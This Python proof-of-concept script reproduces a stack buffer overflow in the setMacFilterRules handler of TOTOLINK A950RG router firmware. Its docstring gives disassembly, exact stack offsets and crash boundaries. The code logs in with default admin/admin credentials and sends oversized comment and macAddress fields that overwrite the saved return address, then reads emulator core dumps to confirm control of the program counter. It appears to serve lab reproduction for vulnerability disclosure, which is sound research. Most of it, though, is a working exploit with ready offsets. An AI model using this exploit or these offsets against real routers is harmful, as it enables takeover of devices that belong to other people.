#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-121600 -- TOTOLINK A950RG stack buffer overflow in
`setting/setMacFilterRules` (lib/cste_modules/firewall.so @0x6C54).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: lib/cste_modules/firewall.so -- setMacFilterRules @ 0x6C54
           (MIPS32 LE, uClibc 0.9.33, non-PIE, no stack canary)
Reached via: POST /cgi-bin/cstecgi.cgi {"topicurl":"setting/setMacFilterRules"}
             lighttpd 1.4.20 -> cstecgi.cgi -> MQTT -> cste_sub -> firewall.so

The bug (verified against the shipped binary, see REPORT-CVE-2026-121600.md)
---------------------------------------------------------------------------
setMacFilterRules reads `addEffect`, `macAddress` and `comment` with
websGetVar() (no length limit).  The branch polarity is the opposite of the
gist claim: after `$s3 = atoi(addEffect)`,

    0x6DB4  bnez $s3, 0x6DD0      ; addEffect != 0  -> apmib_set(122, ...)
                                  ;                     and JUMP OUT (0x6EB4)
                                  ; addEffect == 0  -> fall through to the
                                  ;                     macAddress/comment code

so the vulnerable code is only reached with addEffect == 0 / absent (the
default is "0").

Two unbounded writes in the same frame (frame 0xF8; saved $ra @ sp+0xF4):

  macAddress colon-strip loop, 0x6DE8..0x6E0C
      for each char != ':' :  s[i++] = c;          s[4]  @ sp+0x88
      (no bound; the next local s_1 is at sp+0x98 -> 16-byte gap)

  comment:
      0x6E50..0x6E58   s_1 = "1"                   s_1[68] @ sp+0x98
      0x6E60..0x6E64   strcat(s_1, comment)        UNBOUNDED
      0x6E74..0x6E78   strcpy(&s_2[6], s_1)        UNBOUNDED  s_2 @ sp+0x1C

  after the copies the handler calls apmib_set(131198, s_2), apmib_set(65661,
  s_2), apmib_update_web(4), system("sysconf firewall"), websSetCfgResponse()
  and finally `lw ra,0xf4(sp); ... jr ra`.  Every pointer used after the
  copies lives in a register ($s0..$s5, $gp), not in an overwritten stack
  slot, so NO pointer fix-up is needed (unlike CVE-2026-121597).

Offsets measured in the guest core dumps (evidence/cores-121600/):
  s_1 -> saved $ra = 0xF4-0x98 = 0x5C = 92 bytes; s_1[0] is the "1" prefix,
  so comment byte index k lands at s_1+1+k => comment[91:95] hits $ra.
  s -> saved $ra = 0xF4-0x88 = 0x6C = 108 bytes => macAddress[108:112].
  &s_2[6] -> saved $ra = 0xF4-0x22 = 210 => comment[209:213] (second copy,
  only for comments >= 213 bytes).

Measured comment-length crash boundary (this lab, repeated trials):
  L <= 78  : no crash (normal success response)
  L 79..90 : crash BEFORE the return: overwritten callee-saved $s0..$s3 are
             used by the cste_sub dispatcher afterwards -> SIGSEGV in
             libcjson (pc=0x2b2dd200, ra=0x00402db0 or 0x2b2dd2f4)
  L == 91  : no crash (the NUL terminator lands on the low byte of saved
             $ra -> ra becomes 0x00402d00, a valid in-process address)
  L == 92  : SIGILL (ra=0x00400041, unaligned)
  L 93,94  : SIGSEGV with partially controlled ra (0x00004141 / 0x00414141)
  L == 95  : comment = 'A'*91 + 'BBBB' -> saved $ra = 0x42424242
             -> SIGSEGV, pc == ra == 0x42424242  (PC control)
  L >= 213 : the second copy (&s_2[6]) also reaches $ra (comment[209:213])

macAddress path boundary: no crash up to 96 chars (L 79..96 have no effect
there), first crash at 97 (clobbered $s2), and macAddress = 'A'*108 + 'BBBB'
gives saved $ra = 0x42424242 -> pc == ra == 0x42424242 as well.

This PoC:
  [0] reachability + session: getLanguageCfg (whitelisted; also creates
      /fw/var/kkkkkk which makes the cstecgi gate skip token checks) and
      loginAuth admin/admin -> /fw/var/tmp/cookie_key token
  [1] baseline: addEffect="0", comment 20*'A', valid MAC -> must NOT crash
      (no new guest core, HTTP 200 success)
  [2] marker (comment path): addEffect="0", comment = 'A'*91 + 'BBBB'
      -> new qemu_cste_sub guest core, parse it -> signo=11 and
         pc == ra == 0x42424242 (PC control)
  [3] marker (macAddress path): addEffect="0", macAddress = 'A'*108 + 'BBBB'
      -> new guest core, signo=11 and pc == ra == 0x42424242
  The PoC re-establishes the session after each crash (the entrypoint
  restarts cste_sub and clears /fw/var/tmp/cookie_key).

Usage:
    python3 poc/cve_2026_121600.py --target 127.0.0.1:18103 \
        --container a950rg-121600

`--container` is required for a PASS verdict: the device only reveals the
crash via the qemu-user guest core (/fw/core/qemu_cste_sub_*.core in the
container, mounted from evidence/cores-121600 on the host).  Without it the
PoC cannot obtain a token nor read a core -> FAIL with an explicit reason.
HTTP 200 is NOT success.

Exit code 0 only on PASS.  Last stdout line is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import re
import socket
import struct
import subprocess
import sys
import time

CGI_PATH = "/cgi-bin/cstecgi.cgi"
TOPIC = "setting/setMacFilterRules"
MARKER = 0x42424242          # 'BBBB' (aligned -> pc == ra == marker)

# comment: s_1 @ sp+0x98 holds the "1" prefix at index 0, saved $ra @ sp+0xF4
# => comment byte k lands at s_1 + 1 + k ; k = 91 -> 0xF4
COMMENT_RA_OFFSET = 91
# macAddress: colon-strip loop never writes a NUL terminator; the loop stops
# on the source NUL and s[i] = 0x88 + i ; saved $ra @ 0xF4 => index 108
MAC_RA_OFFSET = 108

BASELINE_COMMENT = "A" * 20
BASELINE_MAC = "AA:BB:CC:DD:EE:FF"
MAC_COMMENT = "x"
CORE_GLOB = "/fw/core/qemu_cste_sub_*.core"


def parse_target(s, default_port=18103):
    host, port = s, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, path=CGI_PATH, timeout=10.0):
    """Raw-socket HTTP/1.0 POST (never goes through http_proxy)."""
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    data = b""
    try:
        s.sendall(req)
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    head = data.split(b"\r\n", 1)[0].decode("latin1", "replace") if data else "<no response>"
    return head, data


def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return r.returncode, r.stdout, r.stderr


# --------------------------------------------------------------------------
# qemu-user MIPS32 guest core parsing (ELF32 LE, NT_PRSTATUS)
#   word 0        si_signo
#   words 24..55  GPRs r0..r31 (r29=sp, r31=ra)
#   word 58       pc
# --------------------------------------------------------------------------
def parse_core(blob):
    if blob[:4] != b"\x7fELF" or blob[4] != 1:
        raise ValueError("not an ELF32 core")
    e_phoff = struct.unpack_from("<I", blob, 28)[0]
    e_phentsize = struct.unpack_from("<H", blob, 42)[0]
    e_phnum = struct.unpack_from("<H", blob, 44)[0]
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = \
            struct.unpack_from("<IIIIIIII", blob, o)
        if p_type != 4:
            continue
        off, end = p_offset, p_offset + p_filesz
        while off < end:
            namesz, descsz, ntype = struct.unpack_from("<III", blob, off)
            off += 12
            off += (namesz + 3) & ~3
            desc = blob[off:off + descsz]
            off += (descsz + 3) & ~3
            if ntype == 1 and descsz >= 64 * 4:
                w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
                gpr = list(w[24:24 + 32])
                return {"signo": w[0], "pc": w[58], "ra": gpr[31],
                        "sp": gpr[29], "gpr": gpr}
    raise ValueError("no NT_PRSTATUS note in core")


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-121600 TOTOLINK A950RG setMacFilterRules overflow PoC")
    ap.add_argument("--target", default="127.0.0.1:18103",
                    help="host:port of the lighttpd exposing /cgi-bin/cstecgi.cgi")
    ap.add_argument("--container", default="a950rg-121600",
                    help="docker container name (required for a PASS verdict)")
    ap.add_argument("--cores-dir", default=None,
                    help="host path of the dir mounted at /fw/core (optional; "
                         "cores are read with docker exec when omitted)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="socket timeout for each HTTP request")
    ap.add_argument("--core-max-wait", type=float, default=6.0,
                    help="how long to wait for the crash core")
    args = ap.parse_args()

    host, port = parse_target(args.target)
    ev = []

    can_inspect = False
    if args.container:
        rc, _, _ = dexec(args.container, "true")
        can_inspect = (rc == 0)
        if not can_inspect:
            print("[!] cannot docker exec into %s" % args.container)

    def cores():
        """Set of qemu_cste_sub guest core basenames currently present."""
        if args.cores_dir:
            d = args.cores_dir
            if not os.path.isdir(d):
                return set()
            return set(f for f in os.listdir(d)
                       if f.startswith("qemu_cste_sub_") and f.endswith(".core"))
        if not can_inspect:
            return set()
        rc, out, _ = dexec(args.container, "ls -1 %s 2>/dev/null" % CORE_GLOB)
        return set(os.path.basename(x.strip()) for x in out.decode("latin1").splitlines()
                   if x.strip())

    def read_core(name):
        if args.cores_dir:
            with open(os.path.join(args.cores_dir, name), "rb") as f:
                return f.read()
        rc, blob, err = dexec(args.container, "cat /fw/core/%s" % name, timeout=60)
        if rc != 0:
            raise RuntimeError("docker exec cat failed: %s" % err.decode("latin1", "replace"))
        return blob

    def started_pids():
        if not can_inspect:
            return []
        r = subprocess.run(["docker", "logs", "--tail", "400", args.container],
                           capture_output=True, timeout=30)
        txt = (r.stdout + r.stderr).decode("latin1", "replace")
        return re.findall(r"cste_sub started pid=(\d+)", txt)

    def session_token():
        """getLanguageCfg + loginAuth admin/admin -> /fw/var/tmp/cookie_key."""
        try:
            http_post(host, port, b'{"topicurl":"setting/getLanguageCfg"}',
                      timeout=args.timeout)
        except OSError:
            pass
        for _ in range(40):
            try:
                _, out = http_post(
                    host, port, b'{"topicurl":"setting/loginAuth","password":"admin"}',
                    timeout=5.0)
            except OSError:
                time.sleep(0.2)
                continue
            if b"jump_page" in out:
                rc, o, _ = dexec(args.container, "cat /fw/var/tmp/cookie_key 2>/dev/null")
                t = o.decode("latin1").strip()
                if t:
                    return t
            time.sleep(0.2)
        return ""

    def wait_core(before, timeout):
        t0 = time.time()
        while time.time() - t0 < timeout:
            new = cores() - before
            if new:
                return sorted(new)[-1]
            time.sleep(0.05)
        return None

    def wait_restart(pid_before, timeout=15.0):
        t0 = time.time()
        while time.time() - t0 < timeout:
            pids = started_pids()
            if pids and pids[-1] != pid_before:
                time.sleep(0.2)
                return pids[-1]
            time.sleep(0.15)
        return ""

    def filter_body(comment, mac, token, add_effect="0"):
        return json.dumps({"topicurl": TOPIC, "enable": "1",
                           "addEffect": add_effect, "macAddress": mac,
                           "comment": comment, "token": token}).encode("latin1")

    print("CVE-2026-121600 TOTOLINK A950RG setMacFilterRules stack overflow")
    print("target = http://%s:%d%s  topic=%s" % (host, port, CGI_PATH, TOPIC))

    # --- step 0: reachability + session ---------------------------------
    try:
        head, out = http_post(host, port, b'{"topicurl":"setting/getLanguageCfg"}',
                              timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL target not reachable: %s" % e)
        return 1
    if not out:
        print("REPRO_VERDICT: FAIL no HTTP response from %s:%d" % (host, port))
        return 1
    if not can_inspect:
        print("REPRO_VERDICT: FAIL no --container: cannot read the token file or "
              "the guest cores (HTTP alone cannot confirm the crash)")
        return 1
    tok = session_token()
    if not tok:
        print("REPRO_VERDICT: FAIL could not obtain a session token "
              "(loginAuth admin/admin -> /fw/var/tmp/cookie_key)")
        return 1
    pid = started_pids()[-1] if started_pids() else ""
    print("[0] reachable (%s); session token %s...; cste_sub pid=%s"
          % (head, tok[:8], pid))

    # --- step 1: baseline (short comment, addEffect=0) must NOT crash ---
    print("[1] baseline: addEffect=0 comment=20*'A' mac=AA:BB:CC:DD:EE:FF")
    before = cores()
    try:
        head_b, body_b = http_post(
            host, port, filter_body(BASELINE_COMMENT, BASELINE_MAC, tok),
            timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL baseline request error: %s" % e)
        return 1
    time.sleep(0.35)
    new_b = cores() - before
    ok_base = not new_b
    print("    HTTP: %s  (%d response bytes)  new core: %s"
          % (head_b, len(body_b), sorted(new_b) or "none"))
    ev.append("baseline_%dB=%s" % (len(BASELINE_COMMENT),
                                   "no-crash" if ok_base else "CRASHED"))

    # --- step 2: marker on the comment path ------------------------------
    payload = ("A" * COMMENT_RA_OFFSET + struct.pack("<I", MARKER).decode("latin1"))
    print("[2] marker (comment): addEffect=0 comment='A'*%d + %s (%d bytes)"
          % (COMMENT_RA_OFFSET, struct.pack("<I", MARKER).hex(), len(payload)))
    before = cores()
    try:
        head_c, body_c = http_post(
            host, port, filter_body(payload, BASELINE_MAC, tok, add_effect="0"),
            timeout=args.timeout)
    except OSError as e:
        print("    request error: %s" % e)
        head_c, body_c = "<error>", b""
    print("    HTTP: %s  (%d response bytes)" % (head_c, len(body_c)))
    core_c = wait_core(before, args.core_max_wait)
    ok_comment = False
    if core_c:
        r = parse_core(read_core(core_c))
        print("    guest core: %s" % core_c)
        print("    signo=%d  pc=0x%08x  ra=0x%08x  sp=0x%08x"
              % (r["signo"], r["pc"], r["ra"], r["sp"]))
        ev.append("comment_core=%s" % core_c)
        ev.append("comment_signo=%d" % r["signo"])
        ev.append("comment_pc=0x%08x" % r["pc"])
        ev.append("comment_ra=0x%08x" % r["ra"])
        ok_comment = (r["signo"] == 11 and r["pc"] == MARKER
                      and r["ra"] == MARKER)
        # wait for the entrypoint to restart cste_sub, then refresh the session
        pid2 = wait_restart(pid)
        tok = session_token()
        pid = pid2 or (started_pids()[-1] if started_pids() else pid)
        print("    restarted cste_sub pid=%s, fresh token=%s"
              % (pid, "yes" if tok else "no"))
    else:
        ev.append("comment_core=none")
        print("    no new qemu_cste_sub guest core appeared")

    # --- step 3: marker on the macAddress (colon-strip loop) path --------
    ok_mac = False
    if tok:
        mp = ("A" * MAC_RA_OFFSET + struct.pack("<I", MARKER).decode("latin1"))
        print("[3] marker (macAddress): addEffect=0 macAddress='A'*%d + %s (%d bytes), "
              "comment='%s'" % (MAC_RA_OFFSET, struct.pack("<I", MARKER).hex(),
                                len(mp), MAC_COMMENT))
        before = cores()
        try:
            head_m, body_m = http_post(
                host, port, filter_body(MAC_COMMENT, mp, tok, add_effect="0"),
                timeout=args.timeout)
        except OSError as e:
            print("    request error: %s" % e)
            head_m, body_m = "<error>", b""
        print("    HTTP: %s  (%d response bytes)" % (head_m, len(body_m)))
        core_m = wait_core(before, args.core_max_wait)
        if core_m:
            rm = parse_core(read_core(core_m))
            print("    guest core: %s" % core_m)
            print("    signo=%d  pc=0x%08x  ra=0x%08x  sp=0x%08x"
                  % (rm["signo"], rm["pc"], rm["ra"], rm["sp"]))
            ev.append("mac_core=%s" % core_m)
            ev.append("mac_signo=%d" % rm["signo"])
            ev.append("mac_pc=0x%08x" % rm["pc"])
            ev.append("mac_ra=0x%08x" % rm["ra"])
            ok_mac = (rm["signo"] == 11 and rm["pc"] == MARKER
                      and rm["ra"] == MARKER)
        else:
            ev.append("mac_core=none")
            print("    no new qemu_cste_sub guest core appeared")
    else:
        ev.append("mac_skipped=no-token")

    ok = ok_base and ok_comment and ok_mac
    if ok:
        print("REPRO_VERDICT: PASS authenticated POST setting/setMacFilterRules "
              "(addEffect=0) unbounded strcat(s_1,comment) / macAddress "
              "colon-strip loop: comment='A'*91+'BBBB' and macAddress="
              "'A'*108+'BBBB' both overwrite saved $ra of setMacFilterRules "
              "(firewall.so @0x6C54) -> cste_sub SIGSEGV with "
              "pc==ra==0x42424242; baseline comment 20 bytes no-crash (%s)"
              % "; ".join(ev))
        return 0
    print("REPRO_VERDICT: FAIL crash/PC-control not confirmed (%s)" % "; ".join(ev))
    return 1


if __name__ == "__main__":
    sys.exit(main())
